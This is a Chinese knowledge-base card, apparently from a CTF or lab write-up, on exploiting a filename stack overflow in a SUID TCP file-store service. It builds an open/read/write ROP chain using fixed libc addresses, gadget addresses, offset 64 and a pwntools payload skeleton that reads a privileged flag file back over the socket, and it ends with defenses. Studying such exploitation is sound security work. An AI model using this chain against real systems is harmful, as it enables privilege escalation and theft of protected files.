---
id: binary-pwn-stack-suid-tcp-filestore-filename-overflow-open-read-write
title: SUID 的 TCP 文件存储服务 文件名缓冲栈溢出：无 ASLR 下 ROP 调 open/read/write 把 flag 读回已连接 socket
type: scenario
domain: binary
path: binary/pwn/stack
technique: suid-tcp-filestore-filename-overflow-open-read-write-rop
tags:
- pwn
- stack-overflow
- rop
- i386
- suid
- tcp-service
- open-read-write
- socket
- orw
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:34:33+08:00'
  notes: 已对照原文与截图核对：nc 端口显示文件存储服务菜单 store/read/exit、gdb 断点处栈上 0x22b8 改为 8889、pattern_offset 0x63413163->offset 64、p read=0xb7f004f0/p write=0xb7f00570/p open=0xb7f00060、pop2ret=0x8048ef7/pop3ret=0x8048ef6、find flag 0x804a128 均与原文一致；原文未贴 exp 源码，PoC 为重组骨架（卡中已注明）。未实机复现。
url: /docs/binary/pwn/stack/binary-pwn-stack-suid-tcp-filestore-filename-overflow-open-read-write/
draft: false
kb_aliases:
- SUID TCP 服务栈溢出 ORW
- 网络服务文件名缓冲区溢出
- open read write ROP socket 回显
- 无 ASLR 固定 libc 地址 ORW
- pop2ret open pop3ret read
- TCP 服务型 ret2open-read-write
---

## 一句话结论

一个 SUID 的 TCP 文件存储服务（`store`/`read`/`exit` 菜单）在 `store` 收完不足量的文件后要求“请输入文件名”时，把“文件名”无边界读入固定缓冲（offset 64 覆盖 EIP）。目标无 ASLR：直接以 gdb 读到的固定 `open`/`read`/`write` 地址和二进制里现成的 `"flag"` 字符串（`find flag`），拼 `open("flag",0) → read(fd,buf,n) → write(connfd,buf,n)` 的 ROP 链，从已连接的 socket 把 flag 读回来。

## 原理

- **服务形态**：SUID 程序 `socket/bind/listen/accept` 后循环读命令；`store` 先问文件长度 N，再读 N 字节内容，读不足时提示“please give a filename”并把文件名读进固定栈缓冲——该读入无边界检查，128 字节 pattern 在第 64 字节覆盖 EIP（`0x63413163`）。
- **SUID 放大**：溢出发生在服务进程内，而其 euid 是程序属主，读到的是特权用户才能读的 flag。
- **输出走连接 fd**：与本地 SUID 程序的 `execve("/bin/sh")` 不同，服务场景标准输入输出是已 accept 的连接 socket（常见 fd 4），ROP 的 `write` 要写到这个 fd 才能把结果送回来；若管道/重定向，可用 `dup2(connfd,1)` 或直接 `write(connfd,...)`。
- **无 ASLR 免泄露**：gdb `p read/write/open` 直接给出固定地址（如 open=0xb7f00060、read=0xb7f004f0、write=0xb7f00570），无需 libc 泄露。
- **字符串与缓冲**：`find flag` 发现二进制数据段现成有 `"flag"` 字符串（0x804a128），省去注入字符串；读缓冲用 .bss 等可写地址。
- **gadget 需求**：cdecl 下 `open(path, flags)` 2 参→`pop2ret`（0x8048ef7）；`read(fd,buf,n)`、`write(fd,buf,n)` 3 参→`pop3ret`（0x8048ef6），每次返回后清栈再 ret 到下一个函数。
- **本地复现**：真服务已占 8888，直接跑 `./target` 会 `error bind()ing!`；gdb 在 main 里找到端口常量（0x22b8）所在栈变量，`set {int}addr = 8889` 改端口后本地起服务调试。

## 触发条件

- 存在 SUID 的 TCP 服务二进制，命令处理中有无边界读入（文件名/消息）可栈溢出。
- 目标无 ASLR（或可先泄露 libc 基址）以硬编码 open/read/write 地址。
- 普通用户可连接该服务端口。
- 二进制内有 `"flag"` 之类字符串或可写缓冲用于二次搬运。
- 能本地起副本调试（端口被真服务占用时需改端口变量）。

## 利用步骤

1. ssh 登录后 `ls`、`./target` → `error bind()ing!`；`netstat -aepn | grep 8888` 看到 `0.0.0.0:8888`，`ps -aux | grep <uid>` 看到属主用户的进程（SUID）。
2. `nc target 8888` 看协议：`Welcome ... store, read, exit.`；`store` → 长度 → 内容 → 出错后索要文件名。
3. gdb：`disas main` 找到端口常量 `0x22b8`（8888）；在存入栈处（main+115 附近）断下，栈上某地址值为 `0x22b8`，`set {int}0xbffff6b0 = 8889`，`c` 后本地服务改听 8889。
4. `pattern_create.rb -l 128` 作为文件名发送 → SIGSEGV，EIP=`0x63413163` → `pattern_offset.rb -q 0x63413163` → offset 64。
5. `p open`、`p read`、`p write` 记地址；`ropgadget` 找 `pop2ret`/`pop3ret`；`find flag` 得 `0x804a128`。
6. 组装：`64 padding + open(0x804a128, 0) + pop2ret + read(open_fd, buf, n) + pop3ret + write(connfd, buf, n) + pop3ret`。
7. 在 `store` 流程的文件名字段发送 payload，从连接读回 flag。

## PoC

```python
from pwn import *
context(log_level='debug', arch='i386')

pop2ret = 0x8048ef7
pop3ret = 0x8048ef6
open_   = 0xb7f00060      # gdb p open（无 ASLR 固定）
read_   = 0xb7f004f0      # gdb p read
write_  = 0xb7f00570      # gdb p write
flag_s  = 0x804a128       # find flag 的二进制内 "flag" 字符串
buf     = 0x804b000       # 可写 .bss 缓冲（按实际 ELF 调整）
connfd  = 4               # accept 后连接 fd（按实际确认）

payload  = b"A" * 64
payload += p32(open_)  + p32(pop2ret) + p32(flag_s) + p32(0)
payload += p32(read_)  + p32(pop3ret) + p32(connfd) + p32(buf) + p32(0x100)  # fd 用 open 返回值/按实际
payload += p32(write_) + p32(pop3ret) + p32(connfd) + p32(buf) + p32(0x100)

r = remote('target', 8888)
# 走 store 流程：发送长度 N → 发送不足量内容 → 在 "please give a filename" 处发送 payload
```

说明：原文未贴出完整 exp 源码，以上为按正文与截图（地址/偏移/菜单流程）重组的等价 PoC；`read` 的 fd 应为 `open` 的返回值（通常 3/4，视已打开 fd 而定），`write` 的 fd 应为 accept 的连接 fd，需按目标实测微调。

## 变体与关联

- **TCP 服务型 ORW 同族**：[[ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw]]（栈迁移到 gift 区复用 fd 后 ORW）、[[binary-pwn-stack-tcp-service-fmtstr-pie-rop-dup2-shell]]（fmtstr 泄露 PIE 后 dup2+execve）、[[binary-pwn-stack-minihttpd-setmode-overflow-ret2getflag]]。
- **SUID 本地版**：[[binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root]]。
- **关联**：[[binary-pwn-rop-getdents64-directory-listing-unknown-flag-filename]]（flag 文件名未知时列目录）、[[binary-pwn-rop-alarm-got-syscall-ret2csu-orw]]。
- **边界**：有 ASLR 需先泄露 libc；二进制无 "flag" 字符串时可 `read` 到 .bss 先写入字符串再 open；连接 fd 不是固定值时要先 dup2 或动态确定。

## 检测与防御

- 编译期：PIE + ASLR、canary、FORTIFY、Full RELRO；去掉 SUID 或最小化权限。
- 代码审计：服务中的 `gets`/`scanf`/`strcpy` 等无边界读入；输入长度校验。
- 运行时：SUID 网络服务的异常崩溃、栈溢出监控（如 `-fstack-protector` + 日志）；限制 SUID 程序的网络绑定能力。
